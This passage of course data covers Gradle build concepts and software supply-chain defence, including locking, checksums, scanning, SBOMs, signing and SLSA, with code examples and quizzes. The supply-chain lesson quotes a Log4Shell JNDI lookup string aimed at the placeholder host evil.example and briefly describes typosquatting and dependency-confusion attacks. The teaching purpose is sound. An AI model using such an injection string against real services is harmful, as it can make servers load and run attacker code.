      p: ['A **task** is a unit of work with a name. Tasks depend on each other: `build` needs `assemble` and `check`, `check` needs `test`, `test` needs `classes` and `testClasses`. Gradle calculates from this a directed graph without cycles and runs only what the requested task needs. `gradle jar` therefore runs **no tests**, unlike `mvn package`.',
        'Your own task: `tasks.register("hello") { doLast { println("hi") } }`. What is directly in the braces is *configuration* and runs whenever the task is configured; what is in `doLast` is *execution*. Confusing the two is the most frequent beginner’s error: “hi” then appears although the task was not run at all. `dependsOn` forces an order, but it is better to connect an output with an input, because the dependency then follows by itself.'],
      c: ['key', 'Work belongs in `doLast` or in a task class, never directly in the configuration block.'], on: ['graph'], f: [['script', 'graph', 'data', 'configures']], o: { mem: { hl: [5] } }, note: 'build → assemble → jar → classes → compileJava      build → check → test', m: ['6', '0', 'execution'] },
    { tag: 'THEORY', n: 'Three phases', h: 'Initialization, configuration, execution',
      p: ['**Initialization**: read `settings.gradle.kts`, which projects are there? **Configuration**: execute the build scripts, calculate the task graph. **Execution**: carry out the tasks. The second phase takes place for **every** call, even for `gradle help`. Whoever reads a file there or asks the network makes each command slow for everybody.',
        'That is why there are *lazy* APIs: `tasks.register` rather than `create`, `Provider` and `Property` rather than ready values. The value is calculated only when a task needs it. The **configuration cache** stores the result of the entire phase and leaps over it the next time. Since version 9 it is the preferred mode, and for version 10 it is announced as the default; with some old plugins it does not work yet.'],
      c: ['warn', 'Code in the configuration phase runs with every call. No I/O there.'], on: ['script', 'graph', 'work'], f: [['script', 'graph', 'data', 'configuration'], ['graph', 'work', 'good', 'execution']], note: 'org.gradle.configuration-cache=true   // gradle.properties', m: ['–', 'configuration', 'all three'] },
    { tag: 'THEORY', n: 'Configurations', h: '`implementation`, `api` and the others',
      p: ['A **configuration** is a named set of dependencies, comparable to a scope. `implementation`: I need it, but my users do not see it when **compiling**. `api` (plugin `java-library`): it appears in my public methods, so my users need it as well. `compileOnly` corresponds to `provided`, `runtimeOnly` to `runtime`, `testImplementation` to `test`. Annotation processors get `annotationProcessor`.',
        'The separation of `api` and `implementation` is a real advance over Maven: users cannot import an internal library by mistake, and if it changes, they need not be **recompiled**. The rule: always start with `implementation`; use `api` only if a type of the library is a parameter, return type or superclass in your public classes.'],
      table: [['Gradle', 'Maven', 'Visible to users when compiling'], ['`api`', 'compile', 'yes'], ['`implementation`', '(compile)', 'no'], ['`compileOnly`', 'provided', 'no'], ['`runtimeOnly`', 'runtime', 'no'], ['`testImplementation`', 'test', 'no']],
      c: ['key', '`implementation` by default. `api` only for what appears in your public signatures.'], on: ['script'], note: 'api(libs.money)   // public Money total()        implementation(libs.guava)   // only inside', m: ['–', '–', 'configuration'] },
    { tag: 'CONCEPT', n: 'Conflicts', h: 'Conflicts: the highest version wins',
      p: ['If two paths want different versions, Gradle takes the **highest**, in contrast to Maven’s nearest. That avoids many a `NoSuchMethodError`, but may bring in a new major version unnoticed. `./gradlew dependencies --configuration runtimeClasspath` prints the tree, with `1.0 -> 2.0` for a raised version; `dependencyInsight --dependency core` explains **why** this one was chosen.',
        'Steering: `constraints { implementation("core") { version { strictly("1.9") } } }` forces, even downwards. `platform(…)` imports a Maven **BOM**, `enforcedPlatform` with force. `exclude` cuts off a branch. `resolutionStrategy.failOnVersionConflict()` reports each conflict as an error. For Spring Boot the plugin supplies the BOM coordinates: `implementation(platform(SpringBootPlugin.BOM_COORDINATES))`.'],
      c: ['tip', '`dependencyInsight` answers “why this version?”, which `dependencies` does not.'], on: ['script', 'graph'], lib: 'Spring Boot 4', note: './gradlew dependencyInsight --dependency jackson-core --configuration runtimeClasspath', m: ['1', '–', 'execution'] },
    { tag: 'SOLUTION', n: 'Catalog', h: 'The version catalog: all versions in one file',
      p: ['`gradle/libs.versions.toml` contains the sections `[versions]`, `[libraries]`, `[bundles]` and `[plugins]`. In the scripts you write `implementation(libs.jackson.databind)`; the IDE completes it, typing errors are found when compiling. Hyphens in the name become dots. All subprojects use the same file, and update robots understand it.',
        'A catalog is only a **list of names**: it does not influence transitive versions. For that you still need a platform. A combination of both is usual: catalog for what you declare yourself, platform for families. Common build logic for several modules does not belong in `subprojects { … }` but in *convention plugins*, small scripts in the included build `build-logic`.'],
      c: ['key', 'Catalog = names and versions of what you declare. Platform = versions for the whole graph.'], on: ['script'], note: 'jackson-databind = { module = "com.fasterxml.jackson.core:jackson-databind", version.ref = "jackson" }', m: ['–', '–', 'configuration'] },
    { tag: 'CONCEPT', n: 'Up to date', h: 'Up to date: compare inputs, skip work',
      p: ['Before each task Gradle calculates a **fingerprint** of all inputs: contents of the source files, class path, compiler options, Java version. If it equals the last one and the outputs are untouched, the task is `UP-TO-DATE` and does not run. It does not compare times but contents: `touch` alone triggers nothing. That is why `clean` is almost never necessary with Gradle.',
        'It continues inside: `compileJava` works **incrementally** and compiles only classes affected by a change. If the change does not concern the public signatures of a module (*ABI*), dependent modules are not recompiled at all: this is *compile avoidance*. For your own tasks declare `@Input`, `@InputFiles`, `@OutputDirectory`; without these declarations your task always runs, or worse, not when it should.'],
      c: ['key', 'Same inputs + unchanged outputs = nothing to do. Contents count, not dates.'], on: ['work'], dim: ['cache'], note: '> Task :compileJava UP-TO-DATE   > Task :test UP-TO-DATE   BUILD SUCCESSFUL in 600ms', m: ['0 of 6', '6', 'execution'] },
    { tag: 'CONCEPT', n: 'Build cache', h: 'The build cache: results from another time or machine',
      p: ['`UP-TO-DATE` knows only the last run in this directory. The **build cache** stores outputs under the hash of the inputs. Go back to yesterday’s branch: `FROM-CACHE`. With a **remote cache** CI fills the store, and your laptop gets results that it never calculated itself. It has to be switched on: `org.gradle.caching=true`.',
        'The condition is that tasks are **deterministic**: same inputs, same outputs. A timestamp in a generated file, an absolute path or the current user name as an input destroy the hits; an *undeclared* input is worse, since then the cache delivers something wrong. Only CI should be allowed to write to the shared cache, for whoever can write there can place foreign classes in your artifact.'],
      c: ['warn', 'An undeclared input makes the cache deliver a wrong result.'], on: ['cache', 'work'], f: [['cache', 'work', 'good', 'FROM-CACHE'], ['work', 'cache', 'data', 'store']], note: 'hash(sources + class path + options + JDK) → outputs', m: ['1 of 6', '5', 'execution'] },
    { tag: 'CASE', n: 'Wrapper', h: 'The wrapper, the daemon and `gradle.properties`',
      p: ['Always `./gradlew`, never an installed `gradle`: the **wrapper** loads the version from `gradle/wrapper/gradle-wrapper.properties`. Update with `./gradlew wrapper --gradle-version 9.9.4`. `gradle-wrapper.jar` is a **binary file in Git that runs on everybody’s computer**; a pull request that alters it deserves mistrust. Enter `distributionSha256Sum`, and let CI compare the JAR with the published checksums.',
        'The **daemon** is a JVM that remains in the background, so that the next build starts warm. If something odd happens, `./gradlew --stop`. In `gradle.properties` are the switches: `org.gradle.parallel=true`, `org.gradle.caching=true`, `org.gradle.configuration-cache=true`, `org.gradle.jvmargs=-Xmx2g`. Passwords belong in `~/.gradle/gradle.properties` or environment variables, not in the project.'],
      c: ['tip', 'Check changes to `gradle-wrapper.jar` like changes to a program, because it is one.'], on: ['script'], bad: [], note: 'distributionSha256Sum=…   validateDistributionUrl=true', m: ['–', '–', 'initialization'] },
    { tag: 'CASE', n: 'Multi-project', h: 'Several subprojects',
      p: ['`include("domain", "app", "web")` in `settings.gradle.kts`; `implementation(project(":domain"))` as a dependency. Paths use colons: `./gradlew :web:test`. Since the graph spans all projects, Gradle automatically builds what `web` needs. The trap of Maven without `-am` does not exist here.',
        'With `parallel` independent projects run simultaneously. `./gradlew test --tests "*OrderTest.cancels"` runs one test, `-x test` leaves out a task, `--continue` goes on after a failure, `--dry-run` only shows the graph. *Composite builds* (`includeBuild("../lib")`) replace a library by its source directory without publishing it: practical for trying out a change in two repositories.'],
      c: ['tip', '`./gradlew build --dry-run` shows what would run, without running it.'], on: ['graph', 'work'], f: [['graph', 'work', 'good', ':domain → :app → :web']], note: './gradlew :web:test --tests "*OrderTest.cancels"', m: [':web and below', '–', 'execution'] },
    { tag: 'PROBLEM', n: 'Errors', h: 'Typical errors, and how to look for them',
      p: ['“Task always runs”: `./gradlew :gen --info` states the reason, for example “Output property has changed”. “Could not find method” or an unresolved reference: the plugin is missing. “Unsupported class file major version”: Gradle runs with a JDK newer than this Gradle version knows. “Configuration cache problems found”: a task accesses `project` during execution.',
        '`--scan` creates a report with times, graph and dependencies, but **uploads it** to Gradle’s server; do not do that with confidential projects, use `--profile` for a local one. `--stacktrace` shows the origin, `./gradlew tasks` lists what is there, `./gradlew properties` the settings. And if the IDE and the console differ, the IDE probably uses another JDK for Gradle.'],
      c: ['warn', '`--scan` publishes details of your build. For internal projects use `--profile`.'], bad: ['work'], on: ['graph'], note: './gradlew test --info   → why was the task not up to date?', m: ['too many', 'too few', 'execution'] },
    { tag: 'TRADE-OFF', n: 'Or Maven?', h: 'Gradle or Maven?',
      p: ['For Gradle: speed through skipping and caches, `api`/`implementation`, own logic without a plugin project, no alternative for Android. For Maven: every project looks the same, hardly any breaks between versions, and it is quickly learnt. Gradle releases a major version every one to two years, and build scripts have to be adapted each time.',
        'The honest rule: for one service with a two-minute build, take what the team knows. For many modules, long builds or special steps Gradle repays the learning. Keep the scripts **declarative**: if there is an `if` with a loop over files in `build.gradle.kts`, it belongs in a task class or a plugin, with a test.'],
      table: [['Criterion', 'Maven', 'Gradle'], ['Model', 'phases', 'task graph'], ['Language', 'XML', 'Kotlin, Groovy'], ['Version conflict', 'nearest', 'highest'], ['Skipping', 'extension', 'built in'], ['`package` / `jar`', 'with tests', 'without tests'], ['Learning', 'short', 'longer']],
      c: ['key', 'Do not decide by taste. Decide by build time, special requirements and the knowledge in the team.'], on: ['script', 'cache'], note: 'boring service → what the team knows      50 modules → Gradle', m: ['–', '–', '–'] },
    { tag: 'INTERVIEW', n: 'Interview', h: 'What is asked about Gradle',
      p: ['*Difference between `implementation` and `api`?* With the consequence: visibility and recompilation. *Why is Gradle faster?* Up-to-date checks, incremental compilation, build cache, daemon, configuration cache, parallelism; say which of them compares what. *Configuration or execution phase?* With the `println` example.',
        '*UP-TO-DATE or FROM-CACHE?* The outputs are still in place, or they were fetched from a store. *How do you resolve conflicts?* Highest version; `dependencyInsight`; constraints or a platform. *What is the wrapper for?* The same version for everybody, and why its JAR is a security issue. *Why not simply `clean build`?* Because it throws away exactly the advantage.'],
      c: ['tip', 'Whoever writes `./gradlew clean build` everywhere has not understood Gradle’s main idea.'], on: ['script', 'graph', 'work', 'cache'], f: [['script', 'graph', 'data', '1'], ['graph', 'work', 'good', '2'], ['cache', 'work', 'good', '3']], note: 'UP-TO-DATE: still there    FROM-CACHE: fetched    NO-SOURCE: nothing to do', m: ['only necessary', 'the rest', 'execution'] },
    { tag: 'RECAP', n: 'Rules', h: 'Gradle: the rules to remember',
      p: ['Scripts configure, tasks work, the graph decides. Declare inputs and outputs, then Gradle skips correctly. No work in the configuration phase.',
        '`implementation` before `api`, versions in the catalog, families through a platform, and the wrapper with a checksum.'],
      table: [['Command', 'Purpose'], ['`./gradlew build`', 'compile, test, pack'], ['`./gradlew test --tests X`', 'a single test'], ['`./gradlew dependencies`', 'tree'], ['`./gradlew dependencyInsight …`', 'why this version'], ['`./gradlew build --dry-run`', 'show the graph'], ['`./gradlew … --info`', 'why was it not skipped'], ['`./gradlew --stop`', 'stop the daemons']],
      c: ['key', 'The fastest task is the one that does not run.'], on: ['script', 'graph', 'work', 'cache'], note: './gradlew build', m: ['only necessary', 'the rest', 'all three'] },
  ],
  code: { title: 'JAVA', name: 'TaskGraph.java', noviz: true, note: 'Gradle’s idea in small: graph, fingerprint of the inputs, up-to-date check and build cache.', src: `import java.util.*;
import java.util.function.*;

public class TaskGraph {
    record Task(String name, List<String> dependsOn, List<String> inputs, UnaryOperator<String> action) {}

    static final Map<String, Task> TASKS = new LinkedHashMap<>();
    static final Map<String, String> files = new TreeMap<>();        // "the file system"
    static final Map<String, String> lastKey = new HashMap<>();      // fingerprint of the last run
    static final Map<String, String> cache = new HashMap<>();        // build cache: key -> output

    static void task(String name, List<String> dependsOn, List<String> inputs, UnaryOperator<String> action) {
        TASKS.put(name, new Task(name, dependsOn, inputs, action));
    }
    static void collect(String name, Set<String> order) {            // dependencies first, each task once
        for (String d : TASKS.get(name).dependsOn()) collect(d, order);
        order.add(name);
    }
    static void gradle(String target) {
        Set<String> order = new LinkedHashSet<>();
        collect(target, order);
        StringBuilder log = new StringBuilder();
        for (String name : order) {
            Task t = TASKS.get(name);
            StringBuilder in = new StringBuilder();
            for (String i : t.inputs()) in.append(i).append('=').append(files.get(i)).append(';');
            String key = name + "|" + in, out = "build/" + name;     // real Gradle uses a hash
            String state;
            if (key.equals(lastKey.get(name)) && files.containsKey(out)) state = " UP-TO-DATE";
            else if (cache.containsKey(key)) { files.put(out, cache.get(key)); state = " FROM-CACHE"; }
            else { files.put(out, t.action().apply(in.toString())); cache.put(key, files.get(out)); state = " run"; }
            lastKey.put(name, key);
            log.append(name).append(state).append(", ");
        }
        System.out.println(log.substring(0, log.length() - 2));
    }

    public static void main(String[] args) {
        files.put("src/main", "class A {}");
        files.put("src/test", "class ATest {}");
        task("compile", List.of(), List.of("src/main"), in -> "classes(" + in.length() + ")");
        task("test", List.of("compile"), List.of("build/compile", "src/test"), in -> "passed");
        task("jar", List.of("compile"), List.of("build/compile"), in -> "jar of " + in);
        task("build", List.of("jar", "test"), List.of("build/jar", "build/test"), in -> "done");

        gradle("jar");                                               // no tests needed
        gradle("build");
        gradle("build");
        files.put("src/test", "class ATest { int x; }");
        gradle("build");                                             // output "passed" is the same: build is skipped
        files.put("src/test", "class ATest {}");                     // back to the old branch
        gradle("build");
        files.keySet().removeIf(f -> f.startsWith("build/"));        // gradle clean
        gradle("build");
    }
}
`, out: `compile run, jar run
compile UP-TO-DATE, jar UP-TO-DATE, test run, build run
compile UP-TO-DATE, jar UP-TO-DATE, test UP-TO-DATE, build UP-TO-DATE
compile UP-TO-DATE, jar UP-TO-DATE, test run, build UP-TO-DATE
compile UP-TO-DATE, jar UP-TO-DATE, test FROM-CACHE, build UP-TO-DATE
compile FROM-CACHE, jar FROM-CACHE, test FROM-CACHE, build FROM-CACHE` },
  codes: [{ title: 'KOTLIN', name: 'build.gradle.kts', note: 'A library module with catalog, platform, toolchain and a task of its own with declared inputs and outputs.', src: `plugins {
    \`java-library\`
}

repositories { mavenCentral() }

java {
    toolchain { languageVersion = JavaLanguageVersion.of(25) }
}

dependencies {
    api(libs.money)                                          // appears in public signatures
    implementation(platform(libs.jackson.bom))               // import a Maven BOM
    implementation(libs.jackson.databind)                    // version from the BOM
    runtimeOnly(libs.postgresql)

    testImplementation(platform(libs.junit.bom))
    testImplementation(libs.junit.jupiter)
    testRuntimeOnly("org.junit.platform:junit-platform-launcher")
}

tasks.test { useJUnitPlatform() }

abstract class WriteVersion : DefaultTask() {
    @get:Input abstract val version: Property<String>        // declared: Gradle can skip
    @get:OutputFile abstract val file: RegularFileProperty
    @TaskAction fun write() = file.get().asFile.writeText(version.get())
}

tasks.register<WriteVersion>("writeVersion") {               // configured only if needed
    version = project.version.toString()
    file = layout.buildDirectory.file("version.txt")
}
` }, { title: 'TOML', name: 'gradle/libs.versions.toml', note: 'The version catalog.', src: `[versions]
jackson = "2.23.1"
junit = "6.1.3"

[libraries]
jackson-bom = { module = "com.fasterxml.jackson:jackson-bom", version.ref = "jackson" }
jackson-databind = { module = "com.fasterxml.jackson.core:jackson-databind" }
junit-bom = { module = "org.junit:junit-bom", version.ref = "junit" }
junit-jupiter = { module = "org.junit.jupiter:junit-jupiter" }
` }, { title: 'JAVA', name: 'HighestWins.java', note: 'Conflict resolution in Gradle: the highest version, unless a strict constraint says otherwise.', src: `import java.util.*;

public class HighestWins {
    static int compare(String a, String b) {
        String[] x = a.split("\\\\."), y = b.split("\\\\.");
        for (int i = 0; i < Math.max(x.length, y.length); i++) {
            int c = Integer.compare(i < x.length ? Integer.parseInt(x[i]) : 0, i < y.length ? Integer.parseInt(y[i]) : 0);
            if (c != 0) return c;
        }
        return 0;
    }
    static String choose(String id, Map<String, String> requests, String strictly) {
        String highest = requests.values().stream().max(HighestWins::compare).orElseThrow();
        String chosen = strictly != null ? strictly : highest;
        requests.forEach((who, v) ->
                System.out.println("  " + who + " wants " + id + ":" + v + (v.equals(chosen) ? "" : " -> " + chosen)));
        return chosen;
    }
    public static void main(String[] args) {
        Map<String, String> requests = new TreeMap<>(Map.of("liba", "1.9", "libb", "1.10", "you", "1.2"));
        System.out.println("highest: " + choose("core", requests, null));
        System.out.println("strictly: " + choose("core", requests, "1.9"));
    }
}
`, out: `  liba wants core:1.9 -> 1.10
  libb wants core:1.10
  you wants core:1.2 -> 1.10
highest: 1.10
  liba wants core:1.9
  libb wants core:1.10 -> 1.9
  you wants core:1.2 -> 1.9
strictly: 1.9` }],
  quiz: [['When is a task `UP-TO-DATE`?', ['If it ran today', 'If the contents of its inputs are the same and the outputs are untouched', 'If its files have an old date'], 1, 'Contents count, not timestamps.'], ['Which configuration should you use by default for a library?', ['`api`', '`compileOnly`', '`implementation`'], 2, '`api` only if its types appear in public signatures.'], ['Does `./gradlew jar` run the tests?', ['No, `jar` does not depend on `test`', 'Yes, always', 'Only in CI'], 0, '`build` runs both.']],
  cheat: ['Three phases: initialization, configuration (every call!), execution.', 'Tasks form a graph; work in `doLast` or a task class; `tasks.register` is lazy.', '`implementation` (hidden) before `api` (public signatures); `compileOnly`, `runtimeOnly`, `testImplementation`.', 'Conflict: highest version; `dependencyInsight` explains; `strictly` and `platform` steer.', 'Catalog `gradle/libs.versions.toml` for names and versions.', 'UP-TO-DATE = same inputs in this directory; FROM-CACHE = from the store.', 'Switches: `org.gradle.caching`, `parallel`, `configuration-cache`.', 'Wrapper with `distributionSha256Sum`; check changes to the JAR.', 'Avoid `clean`; it throws the advantage away.'],
}),
'supply-chain': lesson({
  min: 24,
  learn: ['Name the points at which foreign code gets into your artifact', 'Make a build reproducible and check it', 'Pin versions and contents with locking and checksums', 'Create an SBOM and use it when a new hole becomes known', 'Evaluate findings of a scanner sensibly', 'Tell checksum, signature and provenance apart'],
  met: ['Foreign JARs', 'Checked', 'Answer in'],
  boxes: [['src', 'Sources', 'book', 'your code in Git'], ['deps', 'Dependencies', 'globe', 'code of strangers'], ['build', 'Build', 'gear', 'CI with secrets'], ['art', 'Artifact', 'shield', 'signed, with SBOM']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'DEFENCES', c: ['pin', 'verify', 'scan', 'SBOM', 'reproduce', 'sign'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Who wrote the program that you deliver?',
      p: ['A typical service consists of 5 % own code and 95 % libraries. On 10 December 2021 it became known that **Log4j 2** executed code from a log message (*Log4Shell*, CVE-2021-44228). In thousands of companies the same question was asked: *do we use it, where, in which version?* Some had the answer in ten minutes, others after weeks.',
        'The **software supply chain** is everything that contributes to your artifact: sources, dependencies, plugins, build server, base image, repository. An attacker needs only the weakest link. In 2024 somebody who had been a helpful maintainer for two years hid a back door in the `xz` library (CVE-2024-3094). It was not in the Git repository but only in the released archive.'],
      c: ['key', 'You are responsible for all the code you deliver, not only for the part you wrote.'], bad: ['deps'], dim: ['art'], note: '${jndi:ldap://evil.example/a}   // in a log message, December 2021', m: ['40', 'none', 'weeks'], hub: [['docker', 'container-security']] },
    { tag: 'THEORY', n: 'Attacks', h: 'Where the attackers get in',
      p: ['**Known holes** in old versions: by far the most frequent case, and no refined attack at all. **Typosquatting**: a package with nearly the right name. **Dependency confusion**: your internal name, published publicly with a higher version. **Account takeover**: a genuine maintainer loses the password, and version 1.4.3 contains a thief of credentials.',
        '**Attacks on the build**: a plugin, a CI action or a wrapper JAR runs with access to all secrets. Remember that build plugins and annotation processors **execute code on your computer** while you are building, not only later. Maven Central is comparatively robust, for namespaces are verified and versions immutable, but it does not examine what a JAR does.'],
      table: [['Attack', 'Defence'], ['known hole', 'scan, update quickly'], ['typosquatting', 'review of new dependencies'], ['dependency confusion', 'repository rules for own names'], ['stolen account', 'pin contents, wait a few days'], ['manipulated build', 'short-lived rights, provenance']],
      c: ['warn', 'A Maven plugin runs with your rights as soon as you build. Not only at runtime.'], bad: ['deps', 'build'], f: [['deps', 'build', 'bad', 'code runs']], note: 'org.apache.maven.plugin**s** ≠ org.apache.maven.plugin', m: ['40 + plugins', 'none', '–'] },
    { tag: 'SOLUTION', n: 'Fewer', h: 'The cheapest measure: fewer dependencies',
      p: ['Each library is a permanent obligation. Before adding one: is there something in the JDK? Who maintains it, and when was the last release? How many others does it bring along? Is the licence suitable? For `StringUtils.isBlank` you need no library since Java 11.',
        'Also remove what is unused: `mvn dependency:analyze`, and check the result. What is not on the class path cannot be attacked and cannot raise an alarm. This applies to the container too: an image with only a JRE and your JAR, without shell and package manager, offers less and generates fewer findings that somebody has to evaluate.'],
      c: ['key', 'The best-secured dependency is the one that you do not have.'], on: ['deps'], note: '40 JARs → 31 JARs   // three unused ones and what they brought along', m: ['31', '–', '–'], hub: [['docker', 'dockerfile-basics']] },
    { tag: 'SOLUTION', n: 'Locking', h: 'Pin the versions: locking',
      p: ['**Gradle**: `dependencyLocking { lockAllConfigurations() }`, then `./gradlew dependencies --write-locks`. `gradle.lockfile` lists every resolved artifact, transitive ones included, and belongs in Git. If the result differs, the build fails. An update thereby becomes a visible change in the pull request: “+3 new libraries”.',
        '**Maven** has no lock file. Fixed versions without ranges and without snapshots nevertheless give the same resolution every time, since published POMs do not change. The Enforcer rules `requireReleaseDeps` and `banDynamicVersions` secure this. A lock says *which version*. It does not yet say *which content*.'],
      c: ['tip', 'A lock file turns “somehow newer” into a readable diff.'], on: ['deps'], note: 'com.fasterxml.jackson.core:jackson-core:2.23.1=compileClasspath,runtimeClasspath', m: ['31, fixed', 'version', '–'] },
    { tag: 'SOLUTION', n: 'Verification', h: 'Pin the contents: checksums',
      p: ['A **checksum** (SHA-256) is the fingerprint of a file; one changed bit gives a completely different value. Repositories supply checksums themselves, and Maven compares them (`-C` aborts in the case of a mismatch). But this finds only **transmission errors**: whoever can exchange the JAR on the server can exchange the checksum beside it.',
        'Protection arises only if the expected value comes from **somewhere else**, from your Git. Gradle: `gradle/verification-metadata.xml`, created with `--write-verification-metadata sha256`. Maven: *trusted checksums* of the Resolver, a directory in the project with `failIfMissing`. The first recording is a matter of trust (*trust on first use*); after that every change is noticed. Never use MD5 or SHA-1 for this.'],
      c: ['key', 'A checksum protects only if it comes by another way than the file.'], on: ['deps', 'build'], f: [['deps', 'build', 'good', 'SHA-256 = Git']], note: './gradlew --write-verification-metadata sha256 build', m: ['31, fixed', 'version + content', '–'] },
    { tag: 'SOLUTION', n: 'Reproducible', h: 'Reproducible builds: the same bytes everywhere',
      p: ['A build is **reproducible** if anybody gets byte for byte the same file from the same source with the same tools. Then a second, independent build can prove that the delivered JAR really comes from this source. With `xz` exactly this comparison would have shown the difference between Git and the archive.',
        'What prevents it: timestamps in the ZIP, the order of files in the directory, user name and path in the manifest, a build number, other line endings. Maven: `project.build.outputTimestamp` in the POM; since version 3.10 a default value is active without any setting. Gradle has created reproducible archives by default since version 9. To check: `mvn clean verify artifact:compare`.'],
      c: ['tip', 'Remove build time and user from the artifact. The commit hash says more.'], on: ['build', 'art'], f: [['src', 'build', 'data', 'commit'], ['build', 'art', 'good', 'same bytes']], note: '<project.build.outputTimestamp>2026-12-01T00:00:00Z</project.build.outputTimestamp>', m: ['31, fixed', '+ rebuild', '–'] },
    { tag: 'SOLUTION', n: 'Scanning', h: 'Scanning: compare with known vulnerabilities',
      p: ['A **CVE** is the number of a published vulnerability, **CVSS** its severity from 0 to 10. *OWASP dependency-check* compares your JARs with the NVD database: `mvn dependency-check:check`, with `failBuildOnCVSS` = 7. Without this value the default is 11, and the build never fails. You need an API key for the NVD, otherwise the first download takes very long.',
        'Alternatives with less effort: Dependabot or Renovate (which also open the pull request), Trivy and Grype (also for images), OSV-Scanner. Important: scan **every day**, even if nobody commits. The code stays the same, but knowledge about it grows. And scan what is *running in production*, not only the main branch.'],
      c: ['warn', '`failBuildOnCVSS` has the default 11 of a maximum of 10: the build never fails.'], on: ['deps', 'art'], note: './mvnw org.owasp:dependency-check-maven:13.1.0:check -DfailBuildOnCVSS=7', m: ['31, fixed', '+ known holes', '1 day'], hub: [['docker', 'container-security']] },
    { tag: 'CONCEPT', n: 'Evaluate', h: 'Not every finding is an emergency',
      p: ['A list with 200 findings that nobody reads is worse than none. Ask: is the library in the **artifact** or only in the test? Is the affected function **reachable**? Is the input controlled by strangers? Is it already being exploited (the *KEV* catalogue of CISA, or the EPSS probability)? A 9.8 in a test library is less urgent than a 7.5 in the JSON parser of your public API.',
        '**False alarms** occur because the comparison goes by names. Suppress them in a file with a reason **and an expiry date**. The format for “we are not affected, because…” is called **VEX**. The best strategy remains to update constantly in small steps. Then the correction is a routine pull request, and not a leap over three major versions on a Friday evening.'],
      table: [['Question', 'raises urgency'], ['Scope', 'in the artifact'], ['Reachable?', 'function is called'], ['Input', 'from the internet'], ['Exploited?', 'in the KEV catalogue'], ['Correction', 'available']],
      c: ['key', 'Severity is not risk. Risk = severity × reachability × exposure.'], on: ['deps'], note: '<suppress until="2027-03-31Z"> <notes>only in tests, see SEC-114</notes> … </suppress>', m: ['31, fixed', 'evaluated', '1 day'] },
    { tag: 'SOLUTION', n: 'SBOM', h: 'SBOM: the list of ingredients',
      p: ['A **Software Bill of Materials** lists all components with version, checksum and licence in machine-readable form. Two formats are common: **CycloneDX** (OWASP) and **SPDX** (Linux Foundation). Each component has a **purl**: `pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1`. It is created during the build, since only the build knows what really went in.',
        'The benefit comes later: when the next Log4Shell appears, you search the SBOMs of **all delivered versions**, and do not have to build anything again. Spring Boot supports it directly: with the CycloneDX plugin the SBOM is packed into the JAR and can be retrieved at `/actuator/sbom` (not open to the public, please). Collect them centrally, for example in *Dependency-Track*.'],
      c: ['key', 'An SBOM answers “are we affected, and where?” in minutes instead of weeks.'], on: ['build', 'art'], f: [['build', 'art', 'good', 'JAR + SBOM']], lib: 'Spring Boot 4', note: 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1', m: ['31, listed', '+ SBOM', '10 minutes'] },
    { tag: 'CONCEPT', n: 'Signing', h: 'Signing: who made it?',
      p: ['A checksum says “unchanged”, a **signature** additionally says “by the owner of this key”. The private key signs the hash, anybody can check it with the public one. For Maven Central **PGP** signatures (`.asc` files) are mandatory. But hardly anybody checks them, because you would have to know which key is the right one.',
        '**Sigstore** (`cosign`) solves the key problem: a certificate valid for ten minutes is issued for an identity (“the workflow `release.yml` of this repository”), and the signature ends up in a public log. There is no long-lived key that can be stolen. **Provenance** goes one step further: a signed statement *from which commit, by which build* this file was created.'],
      table: [['Means', 'proves'], ['checksum', 'content unchanged'], ['signature', '+ who signed'], ['provenance', '+ from which source and build']],
      c: ['key', 'Checksum: what. Signature: who. Provenance: from what and how.'], on: ['art'], note: 'cosign verify --certificate-identity=…/release.yml@refs/tags/v2.1.0 …', m: ['31, listed', '+ signature', '10 minutes'] },
    { tag: 'CONCEPT', n: 'SLSA', h: 'Protecting the build itself: SLSA',
      p: ['CI has access to sources, secrets and the repository: the most rewarding target. **SLSA** (pronounced “salsa”) describes levels: **L1** provenance exists, **L2** it is signed and comes from a hosted build platform, **L3** the build is isolated so that even the project’s own developers cannot forge it.',
        'Practical steps: actions by **commit hash** rather than by tag; the job for pull requests gets no secrets; tokens short-lived and with the smallest rights (OIDC instead of a stored password); only the release job may publish; a second person approves. The wrapper JAR is compared with the official checksums. None of this costs more than an afternoon.'],
      c: ['tip', 'Pull requests of strangers must never run in a job that has secrets.'], on: ['build'], f: [['src', 'build', 'data', 'reviewed'], ['build', 'art', 'good', 'provenance']], note: 'uses: actions/checkout@<40-character commit hash>   # not @v6', m: ['31, listed', '+ provenance', '10 minutes'], hub: [['docker', 'ci-cd-docker']] },
    { tag: 'TRADE-OFF', n: 'How much?', h: 'What first, and what the law requires',
      p: ['The order by benefit: (1) automatic updates, (2) daily scan with someone responsible, (3) one repository for everything with rules, (4) SBOM per release, (5) pin contents, (6) signature and provenance. A team without step 1 should not be busy with step 6. There is a tension between “update at once” and “wait a few days until a manipulated version is noticed”: security corrections at once, all others after a waiting period.',
        'In the EU the **Cyber Resilience Act** has made this an obligation for products with digital elements: since 11 September 2026 actively exploited vulnerabilities have to be reported, and from 11 December 2027 the main obligations apply, an SBOM among them. In the USA federal authorities ask for similar evidence. It will therefore appear more and more often in job descriptions.'],
      c: ['key', 'First update automatically and scan, then prove and sign.'], on: ['deps', 'build'], note: 'security fix: today      ordinary update: after 7 days', m: ['31, listed', 'step by step', '10 minutes'] },
    { tag: 'CASE', n: 'Emergency', h: 'The next Log4Shell: a procedure',
      p: ['**1. Affected?** Search the SBOMs of all running versions for the purl; without SBOM, `dependency:tree` in every project and `jar tf` for shaded copies. **2. Reachable?** From the internet, with which rights? **3. Mitigate**: a switch, a rule in the firewall, block outgoing connections. **4. Repair**: pin the version in `dependencyManagement`, build, test, deliver.',
        '**5. Was it exploited?** Look at the logs since the date of the publication, and earlier. If secrets were within reach, replace them. **6. Afterwards**: how long did steps 1 and 4 take? These two times are the best key figures for your supply chain. Practise this once with an invented library before it is serious.'],
      c: ['tip', 'Measure two times: until you know whether you are affected, and until the correction is running.'], bad: ['deps'], on: ['art', 'build'], note: 'search(pkg:maven/org.apache.logging.log4j/log4j-core, < 2.17.1)', m: ['31, listed', 'affected: 2 services', '10 minutes'] },
    { tag: 'INTERVIEW', n: 'Interview', h: 'What you should be able to say',
      p: ['*How do you notice that a library has a hole?* Daily scan, alarm to a responsible person, SBOM for delivered versions. *What do you do with 200 findings?* Sort by reachability and exposure, suppress with reason and date, update in small steps. *What is an SBOM?* List of ingredients, format, when it is created, what for.',
